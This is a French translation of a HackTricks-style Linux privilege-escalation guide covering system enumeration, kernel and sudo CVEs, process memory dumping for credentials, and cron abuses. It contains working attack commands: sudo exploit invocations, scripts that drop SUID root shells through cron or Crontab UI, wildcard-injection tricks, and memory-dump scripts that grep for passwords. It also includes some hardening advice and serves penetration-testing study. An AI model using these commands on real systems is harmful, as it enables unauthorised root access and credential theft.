# <span class="translation-source-anchor" id="linux-privilege-escalation"></span>Élévation de privilèges sous Linux

{{#include ../../../banners/hacktricks-training.md}}

Pour un aperçu plus général et des méthodes historiques d’énumération, consultez g0tmi1k, Payatu, SANS, LPE Workshop, Linux-Privilege-Escalation et linux-private-i, répertoriés dans les références.<sup>[[5]](#references)[[6]](#references)[[7]](#references)[[10]](#references)[[11]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="system-information"></span>Informations système

### <span class="translation-source-anchor" id="os-info"></span>Informations sur le système d’exploitation

Commençons par recueillir des informations sur le système d’exploitation en cours d’exécution

```bash
(cat /proc/version || uname -a ) 2>/dev/null
lsb_release -a 2>/dev/null # old, not by default on many systems
cat /etc/os-release 2>/dev/null # universal on modern systems
```

### Chemin d’accès

Si vous **disposez de droits d’écriture sur un dossier du `PATH`** , vous pourrez peut-être détourner certaines bibliothèques ou certains binaires :

```bash
echo $PATH
```

### <span class="translation-source-anchor" id="env-info"></span>Informations sur l’environnement

Des informations intéressantes, des mots de passe ou des clés d’API dans les variables d’environnement ?

```bash
(env || set) 2>/dev/null
```

### <span class="translation-source-anchor" id="kernel-exploits"></span>Exploits du noyau

Vérifiez la version du noyau et s’il existe un exploit permettant d’élever les privilèges.

La [section Kernel/LPE/CVE](../../main-system-information/kernel-lpe-cves/README.md) regroupe des cas d’élévation de privilèges locale et des liens vers des analyses plus approfondies du noyau Linux dans Binary Exploitation. Vérifiez la compilation et la configuration concernées avant de tester une étude de cas.

```bash
cat /proc/version
uname -a
searchsploit "Linux Kernel"
```

Vous trouverez ici une bonne liste de noyaux vulnérables et des **exploits compilés** : [https://github.com/lucyoa/kernel-exploits](https://github.com/lucyoa/kernel-exploits) et [exploits d’ExploitDB](https://gitlab.com/exploit-database/exploitdb-bin-sploits).<sup>[[12]](#references)</sup>\
Autres sites où trouver des **exploits compilés** : [https://github.com/bwbwbwbw/linux-exploit-binaries](https://github.com/bwbwbwbw/linux-exploit-binaries), [https://github.com/Kabot/Unix-Privilege-Escalation-Exploits-Pack](https://github.com/Kabot/Unix-Privilege-Escalation-Exploits-Pack)

Pour extraire de ce site toutes les versions vulnérables du noyau, vous pouvez procéder ainsi :

```bash
curl https://raw.githubusercontent.com/lucyoa/kernel-exploits/master/README.md 2>/dev/null | grep "Kernels: " | cut -d ":" -f 2 | cut -d "<" -f 1 | tr -d "," | tr ' ' '\n' | grep -v "^\d\.\d$" | sort -u -r | tr '\n' ' '
```

Voici quelques outils qui peuvent aider à rechercher des exploits du noyau :

[linux-exploit-suggester.sh](https://github.com/mzet-/linux-exploit-suggester)\
[linux-exploit-suggester2.pl](https://github.com/jondonas/linux-exploit-suggester-2)\
[linuxprivchecker.py](http://www.securitysift.com/download/linuxprivchecker.py) (à exécuter SUR la victime ; vérifie uniquement les exploits pour le noyau 2.x)

Recherchez toujours **la version du noyau sur Google** ; elle figure peut-être dans un exploit du noyau, ce qui vous permettra de confirmer que cet exploit est valide.

Autres techniques d’exploitation du noyau :

{{#ref}}
../../../binary-exploitation/linux-kernel-exploitation/adreno-a7xx-sds-rb-priv-bypass-gpu-smmu-kernel-rw.md
{{#endref}}
{{#ref}}
../../../binary-exploitation/linux-kernel-exploitation/arm64-static-linear-map-kaslr-bypass.md
{{#endref}}

### CVE-2016-5195 (DirtyCow)

Élévation de privilèges sous Linux – noyau Linux <= 3.19.0-73.8

```bash
# make dirtycow stable
echo 0 > /proc/sys/vm/dirty_writeback_centisecs
g++ -Wall -pedantic -O2 -std=c++11 -pthread -o dcow 40847.cpp -lutil
https://github.com/dirtycow/dirtycow.github.io/wiki/PoCs
https://github.com/evait-security/ClickNRoot/blob/master/1/exploit.c
```

### <span class="translation-source-anchor" id="sudo-version"></span>Version de sudo

D’après les versions vulnérables de sudo indiquées dans :

```bash
searchsploit sudo
```

Vous pouvez vérifier si la version de sudo est vulnérable à l’aide de cette commande grep.

```bash
sudo -V | grep "Sudo ver" | grep "1\.[01234567]\.[0-9]\+\|1\.8\.1[0-9]\*\|1\.8\.2[01234567]"
```

### Sudo < 1.9.17p1

Les versions amont de sudo **de 1.9.14 à 1.9.17** permettent à des utilisateurs locaux non privilégiés d’obtenir les privilèges root via l’option `--chroot` lorsque sudo charge `/etc/nsswitch.conf` depuis un répertoire contrôlé par l’utilisateur ; ce problème a été corrigé en amont dans la version **1.9.17p1**. Vérifiez chaque binaire sudo exécutable doté du bit setuid root dans les chemins concernés, car `sudo -V` ne signale que le binaire sélectionné par `PATH`. Les paquets des distributions peuvent intégrer le correctif sans modifier la chaîne de version amont ; vérifiez donc également l’état du paquet fourni par l’éditeur. Consultez [l’avis du responsable de sudo](https://www.openwall.com/lists/oss-security/2025/06/30/3).<sup>[[28]](#references)[[29]](#references)</sup>

Voici un [PoC](https://github.com/pr0v3rbs/CVE-2025-32463_chwoot) permettant d’exploiter cette [vulnérabilité](https://nvd.nist.gov/vuln/detail/CVE-2025-32463). Avant de lancer l’exploit, vérifiez que votre version de `sudo` est vulnérable et qu’elle prend en charge la fonctionnalité `chroot`.  

Pour plus d’informations, consultez l’[avis original sur la vulnérabilité](https://www.stratascale.com/resource/cve-2025-32463-sudo-chroot-elevation-of-privilege/).<sup>[[28]](#references)</sup>

### <span class="translation-source-anchor" id="sudo-host-based-rules-bypass-cve-2025-32462"></span>Contournement des règles sudo basées sur l’hôte (CVE-2025-32462)

Les versions amont de sudo **de 1.8.8 à 1.9.17** peuvent évaluer les règles sudoers basées sur l’hôte à l’aide du **nom d’hôte fourni par l’utilisateur** de `sudo -h <host>` au lieu du **nom d’hôte réel** ; ce problème a été corrigé en amont dans la version **1.9.17p1**. L’utilisateur doit toujours disposer d’une entrée sudoers correspondante sur l’hôte sélectionné. Vérifiez également les correctifs rétroportés par les éditeurs, les autres binaires sudo ainsi que la politique locale. Consultez [l’avis du responsable de sudo](https://www.openwall.com/lists/oss-security/2025/06/30/2).<sup>[[29]](#references)</sup>

Requirements:
- Version vulnérable de sudo
- Règles sudoers spécifiques à l’hôte (l’hôte n’est ni le nom d’hôte actuel ni `ALL`)

Exemple de modèle sudoers :

```
Host_Alias     SERVERS = devbox, prodbox
Host_Alias     PROD    = prodbox
alice          SERVERS, !PROD = NOPASSWD:ALL
```

Exploitation par usurpation de l’hôte autorisé :

```bash
sudo -h devbox id
sudo -h devbox -i
```

Si la résolution du nom sélectionné est bloquée, vérifiez comment ce nom est résolu sur l’hôte. Le simple fait de voir un nom dans un journal ou un fichier de configuration ne signifie pas qu’il peut être résolu ; de plus, la modification de `/etc/hosts` nécessite généralement des droits d’écriture privilégiés.

#### sudo < v1.8.28

Ce [contournement amont de l’UID Runas](https://ubuntu.com/security/CVE-2019-14287) nécessite une règle sudo effective qui autorise l’exécution d’une commande en tant que n’importe quel utilisateur avec `ALL`, tout en excluant root, par exemple `(ALL, !root) /bin/bash`. L’appelant doit également être autorisé à utiliser cette règle, y compris satisfaire à toute exigence d’authentification. Consultez l’avis de sécurité du paquet installé : les éditeurs ont rétroporté le correctif dans des versions dont le numéro amont affiché est toujours inférieur à 1.8.28. Une règle `!root` ou une ancienne version ne suffit pas, à elle seule, à confirmer l’exposition. Ne testez pas une commande privilégiée lors d’une reconnaissance passive.

```
sudo -u#-1 /bin/bash
```

### <span class="translation-source-anchor" id="dmesg-signature-verification-failed"></span>Échec de la vérification de la signature de dmesg

Consultez la **machine smasher2 de HTB** pour voir un **exemple** d’exploitation possible de cette vulnérabilité

```bash
dmesg 2>/dev/null | grep "signature"
```

### <span class="translation-source-anchor" id="more-system-enumeration"></span>Énumération système complémentaire

```bash
date 2>/dev/null #Date
(df -h || lsblk) #System stats
lscpu #CPU info
lpstat -a 2>/dev/null #Printers info
```

## <span class="translation-source-anchor" id="enumerate-possible-defenses"></span>Énumérer les protections possibles

### AppArmor

```bash
if [ `which aa-status 2>/dev/null` ]; then
    aa-status
  elif [ `which apparmor_status 2>/dev/null` ]; then
    apparmor_status
  elif [ `ls -d /etc/apparmor* 2>/dev/null` ]; then
    ls -d /etc/apparmor*
  else
    echo "Not found AppArmor"
fi
```

### Grsecurity

```bash
((uname -r | grep "\-grsec" >/dev/null 2>&1 || grep "grsecurity" /etc/sysctl.conf >/dev/null 2>&1) && echo "Yes" || echo "Not found grsecurity")
```

### PaX

```bash
(which paxctl-ng paxctl >/dev/null 2>&1 && echo "Yes" || echo "Not found PaX")
```

### Execshield

```bash
(grep "exec-shield" /etc/sysctl.conf || echo "Not found Execshield")
```

### SELinux

```bash
 (sestatus 2>/dev/null || echo "Not found sestatus")
```

### ASLR

```bash
cat /proc/sys/kernel/randomize_va_space 2>/dev/null
#If 0, not enabled
```

## <span class="translation-source-anchor" id="container-breakout"></span>Évasion de conteneur

Si vous êtes dans un conteneur, commencez par la section suivante sur la sécurité des conteneurs, puis passez aux pages sur les abus propres à chaque environnement d’exécution :


{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

## <span class="translation-source-anchor" id="drives"></span>Lecteurs

Vérifiez **ce qui est monté et démonté**, où et pourquoi. Si quelque chose n’est pas monté, vous pouvez essayer de le monter et rechercher des informations privées

```bash
ls /dev 2>/dev/null | grep -i "sd"
cat /etc/fstab 2>/dev/null | grep -v "^#" | grep -Pv "\W*\#" 2>/dev/null
#Check if credentials in fstab
grep -E "(user|username|login|pass|password|pw|credentials)[=:]" /etc/fstab /etc/mtab 2>/dev/null
```

## <span class="translation-source-anchor" id="useful-software"></span>Logiciels utiles

Énumérer les binaires utiles

```bash
which nmap aws nc ncat netcat nc.traditional wget curl ping gcc g++ make gdb base64 socat python python2 python3 python2.7 python2.6 python3.6 python3.7 perl php ruby xterm doas sudo fetch docker lxc ctr runc rkt kubectl 2>/dev/null
```

Vérifiez également si **un compilateur est installé**. Cela peut être utile si vous devez utiliser un exploit du noyau, car il est recommandé de le compiler sur la machine où vous comptez l’utiliser (ou sur une machine similaire).

```bash
(dpkg --list 2>/dev/null | grep "compiler" | grep -v "decompiler\|lib" 2>/dev/null || yum list installed 'gcc*' 2>/dev/null | grep gcc 2>/dev/null; which gcc g++ 2>/dev/null || locate -r "/gcc[0-9\.-]\+$" 2>/dev/null | grep -v "/doc/")
```

### <span class="translation-source-anchor" id="vulnerable-software-installed"></span>Logiciels vulnérables installés

Vérifiez **la version des paquets et des services installés**. Il se peut qu’une ancienne version de Nagios, par exemple, puisse être exploitée pour élever les privilèges…\
Il est recommandé de vérifier manuellement la version des logiciels installés les plus suspects.

```bash
dpkg -l #Debian
rpm -qa #Centos
```

Si vous avez accès à la machine par SSH, vous pouvez également utiliser **OpenVAS** pour rechercher les logiciels obsolètes et vulnérables installés sur la machine.

> [!NOTE] > _Notez que ces commandes affichent beaucoup d’informations qui seront en grande partie inutiles. Il est donc recommandé d’utiliser des applications comme OpenVAS ou équivalentes, qui vérifieront si une version de logiciel installée est vulnérable à des exploits connus._

## <span class="translation-source-anchor" id="processes"></span>Processus

Examinez **les processus** en cours d’exécution et vérifiez si l’un d’eux dispose de **privilèges supérieurs à ceux nécessaires** (par exemple, Tomcat exécuté par root).

```bash
ps aux
ps -ef
top -n 1
```

Vérifiez toujours si des [**débogueurs Electron/CEF/Chromium** sont en cours d’exécution ; vous pourriez les exploiter pour élever vos privilèges](../../software-information/electron-cef-chromium-debugger-abuse.md). **Linpeas** les détecte en recherchant le paramètre `--inspect` dans la ligne de commande du processus.\
Vérifiez également **vos privilèges sur les binaires des processus** ; peut-être pouvez-vous en écraser un.

### <span class="translation-source-anchor" id="cross-user-parent-child-chains"></span>Chaînes parent-enfant entre utilisateurs

Un processus enfant exécuté sous un **utilisateur différent** de celui de son parent n’est pas automatiquement malveillant, mais constitue un **signal de triage** utile. Certaines transitions sont attendues (`root` qui lance un utilisateur de service, gestionnaires de connexion qui créent des processus de session), mais des chaînes inhabituelles peuvent révéler des enveloppes, des outils d’aide au débogage, des mécanismes de persistance ou des limites de confiance d’exécution mal définies.

Vérification rapide :

```bash
ps -eo pid,ppid,user,comm,args --sort=ppid
pstree -alp
```

Si vous trouvez une chaîne surprenante, examinez la ligne de commande du parent ainsi que tous les fichiers qui influencent son comportement (`config`, `EnvironmentFile`, scripts auxiliaires, répertoire de travail, arguments modifiables). Dans plusieurs cas réels d’élévation de privilèges, l’enfant lui-même n’était pas modifiable, mais la **configuration contrôlée par le parent** ou la chaîne de scripts auxiliaires l’était.

### <span class="translation-source-anchor" id="deleted-executables-and-deleted-open-files"></span>Exécutables supprimés et fichiers ouverts puis supprimés

Les artefacts d’exécution restent souvent accessibles **après leur suppression**. C’est utile à la fois pour l’élévation de privilèges et pour récupérer des preuves auprès d’un processus qui a déjà des fichiers sensibles ouverts.

Recherchez les exécutables supprimés :

```bash
pid=<PID>
ls -l /proc/$pid/exe
readlink /proc/$pid/exe
tr '\0' ' ' </proc/$pid/cmdline; echo
```

Si `/proc/<PID>/exe` pointe vers `(deleted)`, le processus exécute toujours en mémoire l’ancienne image binaire. C’est un indice sérieux à examiner, car :

- l’exécutable supprimé peut contenir des chaînes ou des identifiants intéressants
- le processus en cours d’exécution peut encore exposer des descripteurs de fichiers utiles
- un binaire privilégié supprimé peut indiquer une altération récente ou une tentative d’effacement des traces

Récupérez tous les fichiers ouverts puis supprimés :

```bash
lsof +L1
```

Si vous trouvez un descripteur intéressant, récupérez-le directement :

```bash
ls -l /proc/<PID>/fd
cat /proc/<PID>/fd/<FD>
```

C’est particulièrement utile lorsqu’un processus a encore ouvert un secret, un script, une exportation de base de données ou un fichier contenant un indicateur, mais que celui-ci a été supprimé.

### <span class="translation-source-anchor" id="process-monitoring"></span>Surveillance des processus

Vous pouvez utiliser des outils comme [**pspy**](https://github.com/DominicBreuker/pspy) pour surveiller les processus. Cela peut être très utile pour repérer des processus vulnérables qui s’exécutent fréquemment ou lorsque certaines conditions sont réunies.

#### <span class="translation-source-anchor" id="linux-procmon-under-sudo"></span>ProcMon pour Linux avec sudo

[ProcMon pour Linux](https://github.com/microsoft/ProcMon-for-Linux) peut tracer les processus et les appels système sélectionnés, puis enregistrer la trace dans une base SQLite. Si `sudo -l` autorise une commande `procmon` exécutée en tant que root sans restriction, vérifiez si elle pourrait observer les entrées ou les sorties du processus d’un autre utilisateur. Cette permission constitue seulement une piste à examiner : la prise en charge du traçage, la politique effective et l’activité d’un processus approprié sont toutes déterminantes. Les fichiers de trace peuvent contenir des secrets ; examinez donc attentivement les exports autorisés et évitez de collecter des données sur des processus sans rapport.

### <span class="translation-source-anchor" id="process-memory"></span>Mémoire des processus

Certains services d’un serveur stockent des **identifiants en clair dans la mémoire**.\
En général, il faut disposer des **privilèges root** pour lire la mémoire des processus appartenant à d’autres utilisateurs. Cette méthode est donc généralement plus utile lorsque vous êtes déjà root et que vous cherchez d’autres identifiants.\
Cependant, n’oubliez pas qu’**en tant qu’utilisateur ordinaire, vous pouvez lire la mémoire des processus qui vous appartiennent**.

> [!WARNING]
> Notez qu’aujourd’hui, la plupart des machines **n’autorisent pas ptrace par défaut** , ce qui signifie que vous ne pouvez pas vider la mémoire d’autres processus appartenant à votre utilisateur non privilégié.
>
> Le fichier _**/proc/sys/kernel/yama/ptrace_scope**_ contrôle l’accessibilité de ptrace :
>
> - **kernel.yama.ptrace_scope = 0** : tous les processus peuvent être débogués, à condition qu’ils aient le même UID. C’est le fonctionnement classique de ptrace.
> - **kernel.yama.ptrace_scope = 1** : seul un processus parent peut être débogué.
> - **kernel.yama.ptrace_scope = 2** : seul un administrateur peut utiliser ptrace, car cela nécessite la capacité CAP_SYS_PTRACE.
> - **kernel.yama.ptrace_scope = 3** : aucun processus ne peut être tracé avec ptrace. Une fois ce réglage activé, il faut redémarrer la machine pour pouvoir à nouveau utiliser ptrace.

Un processus ayant le même UID qui déverrouille brièvement un coffre-fort de mots de passe peut constituer une frontière distincte entre identifiants. Lorsque le traçage est autorisé, un processus actif dont la mémoire peut être vidée peut révéler le mot de passe du coffre-fort via ses appels système d’entrée ou sa mémoire, même si le fichier chiffré du coffre-fort reste protégé. `ptrace_scope=0` n’est qu’un prérequis : des identifiants correspondants, la possibilité de vider la mémoire de la cible, les autres modules de sécurité Linux et la durée de vie du processus comptent également. Pour qu’une entrée du coffre-fort serve à se connecter en tant que root sous Unix, il faut vérifier séparément la réutilisation des identifiants. L’énumération courante devrait signaler la politique et les chemins des processus ou coffres-forts potentiels, sans capturer les entrées ni afficher de secrets. Consultez la [documentation de Yama du noyau](https://cdn.kernel.org/doc/html/latest/admin-guide/LSM/Yama.html) et les [vérifications d’accès à ptrace](https://man7.org/linux/man-pages/man2/ptrace.2.html).

#### GDB

Si vous avez accès à la mémoire d’un service FTP, par exemple, vous pouvez récupérer le tas et y rechercher ses identifiants.

```bash
gdb -p <FTP_PROCESS_PID>
(gdb) info proc mappings
(gdb) q
(gdb) dump memory /tmp/mem_ftp <START_HEAD> <END_HEAD>
(gdb) q
strings /tmp/mem_ftp #User and password
```

#### <span class="translation-source-anchor" id="gdb-script"></span>Script GDB

```bash:dump-memory.sh
#!/bin/bash
#./dump-memory.sh <PID>
grep rw-p /proc/$1/maps \
    | sed -n 's/^\([0-9a-f]*\)-\([0-9a-f]*\) .*$/\1 \2/p' \
    | while read start stop; do \
    gdb --batch --pid $1 -ex \
    "dump memory $1-$start-$stop.dump 0x$start 0x$stop"; \
done
```

#### <span class="translation-source-anchor" id="procpidmaps--procpidmem"></span>/proc/$pid/maps et /proc/$pid/mem

Pour un identifiant de processus donné, **maps indique comment la mémoire est mappée dans l’espace d’adresses virtuelles de ce processus** ; il indique également les **permissions de chaque région mappée**. Le pseudo-fichier **mem** **expose la mémoire proprement dite du processus**. Le fichier **maps** nous indique quelles **régions de mémoire sont lisibles** et leurs décalages. Nous utilisons ces informations pour **nous positionner dans le fichier mem et vider toutes les régions lisibles** dans un fichier.

```bash
procdump()
(
    cat /proc/$1/maps | grep -Fv ".so" | grep " 0 " | awk '{print $1}' | ( IFS="-"
    while read a b; do
        dd if=/proc/$1/mem bs=$( getconf PAGESIZE ) iflag=skip_bytes,count_bytes \
           skip=$(( 0x$a )) count=$(( 0x$b - 0x$a )) of="$1_mem_$a.bin"
    done )
    cat $1*.bin > $1.dump
    rm $1*.bin
)
```

#### /dev/mem

`/dev/mem` donne accès à la mémoire **physique** du système, et non à sa mémoire virtuelle. L’espace d’adressage virtuel du noyau est accessible à l’aide de /dev/kmem.\
En général, `/dev/mem` est accessible en lecture uniquement par **root** et le groupe **kmem** .

```
strings /dev/mem -n10 | grep -i PASS
```

### <span class="translation-source-anchor" id="procdump-for-linux"></span>ProcDump pour Linux

ProcDump est une adaptation pour Linux de l’outil classique ProcDump de la suite Sysinternals pour Windows. Téléchargez-le ici : [https://github.com/Sysinternals/ProcDump-for-Linux](https://github.com/Sysinternals/ProcDump-for-Linux)

```
procdump -p 1714

ProcDump v1.2 - Sysinternals process dump utility
Copyright (C) 2020 Microsoft Corporation. All rights reserved. Licensed under the MIT license.
Mark Russinovich, Mario Hewardt, John Salem, Javid Habibi
Monitors a process and writes a dump file when the process meets the
specified criteria.

Process:		sleep (1714)
CPU Threshold:		n/a
Commit Threshold:	n/a
Thread Threshold:		n/a
File descriptor Threshold:		n/a
Signal:		n/a
Polling interval (ms):	1000
Threshold (s):	10
Number of Dumps:	1
Output directory for core dumps:	.

Press Ctrl-C to end monitoring without terminating the process.

[20:20:58 - WARN]: Procdump not running with elevated credentials. If your uid does not match the uid of the target process procdump will not be able to capture memory dumps
[20:20:58 - INFO]: Timed:
[20:21:00 - INFO]: Core dump 0 generated: ./sleep_time_2021-11-03_20:20:58.1714
```

### <span class="translation-source-anchor" id="tools"></span>Outils

Pour vider la mémoire d’un processus, vous pouvez utiliser :

- [**https://github.com/Sysinternals/ProcDump-for-Linux**](https://github.com/Sysinternals/ProcDump-for-Linux)
- [**https://github.com/hajzer/bash-memory-dump**](https://github.com/hajzer/bash-memory-dump) (root) - \_Vous pouvez supprimer manuellement la nécessité des privilèges root et vider la mémoire du processus dont vous êtes propriétaire.
- Script A.5 de [**https://www.delaat.net/rp/2016-2017/p97/report.pdf**](https://www.delaat.net/rp/2016-2017/p97/report.pdf) (les privilèges root sont requis)

### <span class="translation-source-anchor" id="credentials-from-process-memory"></span>Identifiants présents dans la mémoire des processus

#### <span class="translation-source-anchor" id="manual-example"></span>Exemple manuel

Si vous constatez que le processus d’authentification est en cours d’exécution :

```bash
ps -ef | grep "authenticator"
root      2027  2025  0 11:46 ?        00:00:00 authenticator
```

Vous pouvez vider la mémoire du processus (consultez les sections précédentes pour découvrir différentes méthodes) et rechercher les identifiants dans cette mémoire :

```bash
./dump-memory.sh 2027
strings *.dump | grep -i password
```

#### mimipenguin

L’outil [**https://github.com/huntergregal/mimipenguin**](https://github.com/huntergregal/mimipenguin) va **voler les identifiants en clair présents dans la mémoire** et dans certains **fichiers connus**. Il nécessite les privilèges root pour fonctionner correctement.

| Fonctionnalité                                           | Nom du processus         |
| ------------------------------------------------- | -------------------- |
| Mot de passe GDM (bureau Kali, bureau Debian)       | gdm-password         |
| Trousseau de clés GNOME (bureau Ubuntu, bureau Arch Linux) | gnome-keyring-daemon |
| LightDM (bureau Ubuntu)                          | lightdm              |
| VSFTPd (connexions FTP actives)                   | vsftpd               |
| Apache2 (sessions HTTP Basic Auth actives)         | apache2              |
| OpenSSH (sessions SSH actives - utilisation de sudo)        | sshd:                |

#### <span class="translation-source-anchor" id="search-regexestruffleproc"></span>Expressions régulières de recherche/[truffleproc](https://github.com/controlplaneio/truffleproc)

```bash
# un truffleproc.sh against your current Bash shell (e.g. $$)
./truffleproc.sh $$
# coredumping pid 6174
Reading symbols from od...
Reading symbols from /usr/lib/systemd/systemd...
Reading symbols from /lib/systemd/libsystemd-shared-247.so...
Reading symbols from /lib/x86_64-linux-gnu/librt.so.1...
[...]
# extracting strings to /tmp/tmp.o6HV0Pl3fe
# finding secrets
# results in /tmp/tmp.o6HV0Pl3fe/results.txt
```

## <span class="translation-source-anchor" id="scheduledcron-jobs"></span>Tâches planifiées/Cron

### <span class="translation-source-anchor" id="crontab-ui-alseambusher-running-as-root--web-based-scheduler-privesc"></span>Interface utilisateur Crontab (alseambusher) exécutée en tant que root – élévation de privilèges via un planificateur Web

Si un panneau Web « Crontab UI » (alseambusher/crontab-ui) s’exécute en tant que root et est uniquement lié à l’interface de bouclage, vous pouvez tout de même y accéder via une redirection de port local SSH et créer une tâche privilégiée pour élever vos privilèges.<sup>[[1]](#references)[[4]](#references)</sup>

Chaîne typique
- Repérez le port accessible uniquement via l’interface de bouclage (par ex. 127.0.0.1:8000) et le domaine d’authentification Basic Auth via `ss -ntlp` / `curl -v localhost:8000`
- Trouvez les identifiants dans les éléments opérationnels :
  - Sauvegardes/scripts avec `zip -P <password>`
  - unité systemd exposant `Environment="BASIC_AUTH_USER=..."`, `Environment="BASIC_AUTH_PWD=..."`
- Créez le tunnel et connectez-vous :
```bash
ssh -L 9001:localhost:8000 user@target
# browse http://localhost:9001 and authenticate
```
- Créez une tâche avec des privilèges élevés et exécutez-la immédiatement (elle dépose un shell SUID) :
```bash
# Name: escalate
# Command:
cp /bin/bash /tmp/rootshell && chmod 6777 /tmp/rootshell
```
- Utilisez-le :
```bash
/tmp/rootshell -p   # root shell
```

Renforcement de la sécurité
- N’exécutez pas Crontab UI en tant que root ; limitez-le à un utilisateur dédié et à des permissions minimales
- Liez-le à localhost et restreignez également l’accès via un pare-feu/VPN ; ne réutilisez pas les mots de passe
- Évitez d’intégrer des secrets dans les fichiers d’unité ; utilisez des gestionnaires de secrets ou un fichier EnvironmentFile accessible uniquement à root
- Activez l’audit et la journalisation pour les exécutions de tâches à la demande

Vérifiez si une tâche planifiée est vulnérable. Vous pouvez peut-être tirer parti d’un script exécuté par root (vulnérabilité liée aux caractères génériques ? Pouvez-vous modifier les fichiers utilisés par root ? Utiliser des liens symboliques ? Créer des fichiers spécifiques dans le répertoire utilisé par root ?).

```bash
crontab -l
ls -al /etc/cron* /etc/at*
cat /etc/cron* /etc/at* /etc/anacrontab /var/spool/cron/crontabs/root 2>/dev/null | grep -v "^#"
```

Si `run-parts` est utilisé, vérifiez quels noms seront réellement exécutés :

```bash
run-parts --test /etc/cron.hourly
run-parts --test /etc/cron.daily
```

Cela évite les faux positifs. Un répertoire périodique accessible en écriture n’est utile que si le nom de fichier de votre charge utile correspond aux règles locales de `run-parts`.

### <span class="translation-source-anchor" id="cron-path"></span>Chemin de Cron

Par exemple, dans _/etc/crontab_ , vous pouvez trouver le PATH : _PATH=**/home/user**:/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin_

(_Notez que l’utilisateur « user » dispose de droits d’écriture sur /home/user_)

Si, dans cette crontab, l’utilisateur root tente d’exécuter une commande ou un script sans définir le chemin. Par exemple : _\* \* \* \* root overwrite.sh_\
Vous pouvez alors obtenir un shell root en utilisant :

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > /home/user/overwrite.sh
#Wait cron job to be executed
/tmp/bash -p #The effective uid and gid to be set to the real uid and gid
```

### <span class="translation-source-anchor" id="cron-using-a-script-with-a-wildcard-wildcard-injection"></span>Cron utilisant un script avec un caractère générique (injection par caractère générique)

Si un script exécuté en tant que root contient un « \* » dans une commande, vous pourriez exploiter cela pour provoquer des effets inattendus (comme une élévation de privilèges). Exemple :

```bash
rsync -a *.sh rsync://host.back/src/rbd #You can create a file called "-e sh myscript.sh" so the script will execute our script
```

**Si le caractère générique est précédé d’un chemin comme** _**/some/path/\***_ **, il n’est pas vulnérable (même** _./\*_ **ne l’est pas).**

Consultez la page suivante pour découvrir d’autres astuces d’exploitation des caractères génériques :


{{#ref}}
../../interesting-files-permissions/wildcards-spare-tricks.md
{{#endref}}


### <span class="translation-source-anchor" id="bash-arithmetic-expansion-injection-in-cron-log-parsers"></span>Injection par expansion arithmétique de Bash dans les analyseurs de journaux cron

L’arithmétique de Bash peut interpréter du texte non fiable comme une expression. Dans les contextes Bash concernés, un indice de tableau à l’intérieur de cette expression peut évaluer une substitution de commande. Si un analyseur/cron privilégié insère du texte de journal contrôlé par un attaquant dans une telle comparaison arithmétique, la substitution peut s’exécuter avec l’identité de l’analyseur.<sup>[[22]](#references)</sup> Cela dépend de l’expression Bash exacte et de la version ; une chaîne `$(...)0` isolée dans une variable développée ne constitue pas, à elle seule, une démonstration fiable d’une nouvelle évaluation.

L’entrée peut également provenir des métadonnées d’un fichier ou d’un autre champ lu depuis un emplacement accessible en écriture à l’utilisateur. Par exemple, un script de nettoyage privilégié qui lit une balise `Producer` d’image et la compare avec `[[ "$producer" -eq "expected" ]]` effectue une comparaison arithmétique, même si la variable est entre guillemets. Déterminez l’identité utilisée pour la tâche planifiée, les fichiers pouvant fournir la balise, les transformations effectuées avant la comparaison et le comportement exact de Bash. Pour les libellés textuels, utilisez une comparaison de chaînes ; pour les nombres, validez que l’entrée ne contient que des chiffres décimaux avant toute opération arithmétique. Consultez les [règles de l’arithmétique Bash](https://www.gnu.org/software/bash/manual/html_node/Shell-Arithmetic.html).

- Schéma typiquement vulnérable :
  ```bash
  #!/bin/bash
  # Example: parse a log and "sum" a count field coming from the log
  while IFS=',' read -r ts user count rest; do
      # count is untrusted if the log is attacker-controlled
      (( total += count ))     # or: let "n=$count"
  done < /var/www/app/log/application.log
  ```

- Test local sûr du comportement du mécanisme d’indice de tableau (sans processus privilégié ni modification de fichier) :
  ```bash
  code='x[$(printf marker >&2)]'
  [[ 200 -eq "$code" ]]
  # Bash may print "marker" while evaluating the arithmetic operand.
  ```

Examinez le script réellement planifié et le chemin littéral de l’entrée qu’il ouvre. Même si le fichier journal lui-même n’est pas accessible en écriture, un utilisateur qui peut écrire dans son répertoire parent non sticky et le parcourir peut être en mesure de remplacer son entrée de répertoire ; `namei -l` aide à distinguer ces permissions. Un autre chemin de journal accessible en écriture, un planificateur illisible ou un analyseur qui n’évalue jamais ce champ comme une expression arithmétique Bash ne suffit pas à établir cette voie.

### <span class="translation-source-anchor" id="cron-script-overwriting-and-symlink"></span>Écrasement de script Cron et lien symbolique

Si vous **pouvez modifier un script cron** exécuté par root, vous pouvez très facilement obtenir un shell :

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > </PATH/CRON/SCRIPT>
#Wait until it is executed
/tmp/bash -p
```

Si le script exécuté par root utilise un **répertoire auquel vous avez un accès complet**, il peut être utile de supprimer ce dossier et d'**y créer un lien symbolique vers un autre dossier** qui contient un script que vous contrôlez

```bash
ln -d -s </PATH/TO/POINT> </PATH/CREATE/FOLDER>
```

### <span class="translation-source-anchor" id="symlink-validation-and-safer-file-handling"></span>Validation des liens symboliques et gestion plus sûre des fichiers

Lors de l’examen de scripts ou de binaires privilégiés qui lisent ou écrivent des fichiers par chemin, vérifiez la gestion des liens :

- `stat()` suit un lien symbolique et renvoie les métadonnées de la cible.
- `lstat()` renvoie les métadonnées du lien lui-même.
- `readlink -f` et `namei -l` permettent de résoudre la cible finale et d’afficher les permissions de chaque composant du chemin.

```bash
readlink -f /path/to/link
namei -l /path/to/link
```

Pour les défenseurs et les développeurs, les pratiques plus sûres contre les attaques par liens symboliques comprennent :

- `O_EXCL` avec `O_CREAT` : échoue si le chemin existe déjà (bloque les liens ou fichiers créés au préalable par un attaquant).
- `openat()` : opère relativement à un descripteur de fichier de répertoire de confiance.
- `mkstemp()` : crée des fichiers temporaires de manière atomique avec des permissions sécurisées.

### <span class="translation-source-anchor" id="custom-signed-cron-binaries-with-writable-payloads"></span>Binaires cron signés sur mesure avec charges utiles modifiables
